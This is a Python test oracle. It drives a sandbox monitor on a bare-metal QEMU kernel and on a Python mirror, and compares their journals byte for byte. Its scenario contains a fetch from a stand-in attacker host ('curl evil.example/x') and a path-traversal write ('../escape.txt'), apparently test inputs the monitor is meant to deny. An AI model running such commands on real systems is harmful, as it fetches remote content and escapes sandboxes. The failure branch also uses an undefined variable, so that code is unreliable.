"""Days 11-12: the byte-diff oracle — two kernels, one contract.

The metal image runs the canned scenario on QEMU; a Python mirror drives
the FROZEN kernel (src/ledger.py + src/monitor.py) through the identical
scenario, decision for decision, receipt for receipt. The two journals
must be BYTE-IDENTICAL. If they are, the metal implementation is not
"compatible" by assertion — it is the same contract, proved.
"""
import json
import os
import sys
import tempfile

REPO = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(REPO, "src"))
sys.path.insert(0, os.path.join(REPO, "metal", "tools"))

BASE_MS = 1_760_000_000_000
RUN_ID = "metal"
GOAL = "witness the monitor on metal"
ALLOW = ["echo"]

SCENARIO = [
    ("run_command", ["echo", "hello", "metal"]),
    ("run_command", ["curl", "evil.example/x"]),
    ("write_file", "../escape.txt"),
    ("write_file", "note.txt"),
]
FINAL = "done: the monitor works on metal"


def mirror_journal(path):
    from ledger import Ledger, LogicalClock
    from monitor import decide
    led = Ledger(path, clock=LogicalClock(BASE_MS)).open()

    def finish(payload_type, payload):
        led.append(payload_type, payload)

    finish("run.started", {"capabilities": {}, "goal": GOAL, "run_id": RUN_ID})
    n = 0
    for kind, arg in SCENARIO:
        n += 1
        iid = f"intent-{n}"
        if kind == "run_command":
            finish("intent.proposed", {
                "intent": {"argv": arg, "kind": "run_command"},
                "intent_id": iid, "run_id": RUN_ID})
            v = decide({"kind": "run_command", "argv": arg},
                       {"allow_commands": ALLOW})
            if v["decision"] == "admit":
                finish("intent.admitted", {
                    "capability": v["capability"], "intent_id": iid,
                    "reason": v["reason"], "run_id": RUN_ID})
                nbytes = sum(len(w) + 1 for w in arg)
                finish("effect.executed", {
                    "intent_id": iid,
                    "receipt": {"bytes": nbytes, "kind": "write_console"},
                    "run_id": RUN_ID})
            else:
                finish("intent.denied", {
                    "intent_id": iid, "reason": v["reason"],
                    "run_id": RUN_ID})
        else:
            finish("intent.proposed", {
                "intent": {"kind": "write_file", "path": arg},
                "intent_id": iid, "run_id": RUN_ID})
            v = decide({"kind": "write_file", "path": arg}, {})
            if v["decision"] == "admit":
                finish("intent.admitted", {
                    "capability": v["capability"], "intent_id": iid,
                    "reason": v["reason"], "run_id": RUN_ID})
                finish("effect.executed", {
                    "intent_id": iid,
                    "receipt": {"bytes": len(arg), "kind": "write_console"},
                    "run_id": RUN_ID})
            else:
                finish("intent.denied", {
                    "intent_id": iid, "reason": v["reason"],
                    "run_id": RUN_ID})
    finish("run.finished", {"answer": FINAL, "run_id": RUN_ID})
    with open(path, encoding="utf-8") as f:
        lines = [l for l in f.read().split("\n") if l]
    led.close()
    return lines


def main():
    from metal_drive_lib import drive
    cmds = ["BEGIN"]
    for kind, arg in SCENARIO:
        if kind == "run_command":
            cmds.append("INTENT run_command " + " ".join(arg))
        else:
            cmds.append("INTENT write_file " + arg)
    cmds.append("FINAL " + FINAL)

    tmp = os.environ.get("TEMP", "/tmp")
    metal_log = os.path.join(tmp, "day1112-metal.log")
    code, text = drive(cmds, metal_log)
    metal_lines = [l[len("JOURNAL "):].rstrip("\r")
                   for l in text.split("\n")
                   if l.startswith("JOURNAL ")]
    mirror_path = os.path.join(tmp, "day1112-mirror.jsonl")
    if os.path.exists(mirror_path):
        os.remove(mirror_path)  # the Ledger resumes existing journals
    mirror_lines = mirror_journal(mirror_path)

    print(f"metal journal:  {len(metal_lines)} records")
    print(f"python mirror: {len(mirror_lines)} records")
    if len(metal_lines) == 0:
        print("--- metal console dump (first 800 chars) ---")
        print(text[:800])
        print("--- qemu exit code:", code, "---")
        err = log_path + ".qemu-stderr"
        if os.path.exists(err):
            print("--- qemu stderr (first 500) ---")
            print(open(err, errors="replace").read()[:500])
    if len(metal_lines) != len(mirror_lines):
        print("ORACLE: FAIL (record count)")
        return 1
    diffs = 0
    for i, (m, p) in enumerate(zip(metal_lines, mirror_lines)):
        if m != p:
            diffs += 1
            if diffs <= 3:
                print(f"seq {i} METAL : {m[:120]}")
                print(f"seq {i} PYTHON: {p[:120]}")
    if diffs:
        print(f"ORACLE: FAIL ({diffs} differing records)")
        return 1
    # identical bytes, record for record — and the chain verifies too
    records = [json.loads(l) for l in metal_lines]
    from ledger import verify_chain
    verify_chain(records)
    print("ORACLE: PASS — metal and Python journals are BYTE-IDENTICAL, "
          f"{len(records)} records, chain verified")
    return 0


if __name__ == "__main__":
    sys.exit(main())
